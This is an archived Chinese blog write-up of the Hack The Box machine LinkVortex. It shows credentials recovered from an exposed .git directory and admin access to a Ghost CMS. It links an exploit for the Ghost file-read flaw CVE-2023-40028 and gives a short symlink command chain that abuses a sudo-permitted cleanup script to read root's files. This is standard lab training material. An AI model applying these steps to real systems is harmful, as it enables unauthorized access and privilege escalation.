---
title: HTB-LinkVortex
author: xyaxxya
blog_name: Yiyi
blog_url: https://xyaxxya.github.io/
source_url: https://xyaxxya.github.io/posts/d681991e.html
published_at: '2025-03-21'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- 渗透
- HTB
summary: fscan扫描没什么内容 目录扫描扫到 一个登录框，但是暂时利用不起来 fuzz出一个 Launching Soon git泄露 githack和githacker拉下来不大一样 可以获取到一些敏感信息泄露 学到了一个新姿势
  可以关注/.git/logs/HEAD是对应的上传…
license: 版权归原作者所有
content_hash: sha256:f492e866b483cd8468c9c3ad7d8d8613d39a79208dd82e0f37b182842858c840
---

> **原文标题**：HTB-LinkVortex
> **作者 / 博客**：xyaxxya（[Yiyi](https://xyaxxya.github.io/)）
> **原文链接**：<https://xyaxxya.github.io/posts/d681991e.html>
> **发布日期**：2025-03-21 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

fscan扫描没什么内容 目录扫描扫到

text复制

```
http://linkvortex.htb/robots.txt
```

text复制

```
User-agent: *
Sitemap: http://linkvortex.htb/sitemap.xml
Disallow: /ghost/
Disallow: /p/
Disallow: /email/
Disallow: /r/
```

一个登录框，但是暂时利用不起来

![image-20250321153848230](./images/01.webp)

fuzz出一个`[Launching Soon](http://dev.linkvortex.htb/)`

![image-20250321154500599](./images/02.webp)

git泄露

![image-20250321154546045](./images/03.png)

githack和githacker拉下来不大一样

可以获取到一些敏感信息泄露

text复制

```
const email = 'test@example.com';
const password = 'OctopiFociPilfer45';
```

学到了一个新姿势

可以关注/.git/logs/HEAD是对应的上传者的相关信息

text复制

```
0000000000000000000000000000000000000000 299cdb4387763f850887275a716153e84793077d root <dev@linkvortex.htb> 1730322603 +0000	clone: from https://github.com/TryGhost/Ghost.git
```

将dev改为admin后登录

text复制

```
admin@linkvortex.htb
OctopiFociPilfer45
```

查阅到版本为[5.58.0](https://github.com/TryGhost/Ghost/releases/tag/v5.58.0)

[0xDTC/Ghost-5.58-Arbitrary-File-Read-CVE-2023-40028: CVE-2023-40028 affects Ghost, an open source content management system, where versions prior to 5.59.1 allow authenticated users to upload files that are symlinks. This can be exploited to perform an arbitrary file read of any file on the host operating system.](https://github.com/0xDTC/Ghost-5.58-Arbitrary-File-Read-CVE-2023-40028)

![image-20250322124858385](./images/04.webp)

拿其他账号的账号密码

![image-20250322124956985](./images/05.webp)

text复制

```
"user": "bob@linkvortex.htb",
"pass": "fibber-talented-worth"
```

ssh连接后拿user.txt

![image-20250322125129012](./images/06.webp)

sudo -l发现(ALL) NOPASSWD: /usr/bin/bash /opt/ghost/clean_symlink.sh *.png

![image-20250322125206795](./images/07.webp)

**clean_symlink.sh**

bash复制

```bash
#!/bin/bash

QUAR_DIR="/var/quarantined"

if [ -z $CHECK_CONTENT ];then
  CHECK_CONTENT=false
fi

LINK=$1

if ! [[ "$LINK" =~ \.png$ ]]; then
  /usr/bin/echo "! First argument must be a png file !"
  exit 2
fi

if /usr/bin/sudo /usr/bin/test -L $LINK;then
  LINK_NAME=$(/usr/bin/basename $LINK)
  LINK_TARGET=$(/usr/bin/readlink $LINK)
  if /usr/bin/echo "$LINK_TARGET" | /usr/bin/grep -Eq '(etc|root)';then
    /usr/bin/echo "! Trying to read critical files, removing link [ $LINK ] !"
    /usr/bin/unlink $LINK
  else
    /usr/bin/echo "Link found [ $LINK ] , moving it to quarantine"
    /usr/bin/mv $LINK $QUAR_DIR/
    if $CHECK_CONTENT;then
      /usr/bin/echo "Content:"
      /usr/bin/cat $QUAR_DIR/$LINK_NAME 2>/dev/null
    fi
  fi
fi
```

经典软链接利用

bash复制

```bash
bob@linkvortex:~$ ln -s /root/root.txt 1.txt
bob@linkvortex:~$ ln -s /home/bob/1.txt 1.png
bob@linkvortex:~$ sudo CHECK_CONTENT=true /usr/bin/bash /opt/ghost/clean_symlink.sh /home/bob/1.png
Link found [ /home/bob/1.png ] , moving it to quarantine
Content:
xxxxxxxxxxxxxxxxxxx
bob@linkvortex:~$
```

![image-20250322130350143](./images/08.webp)
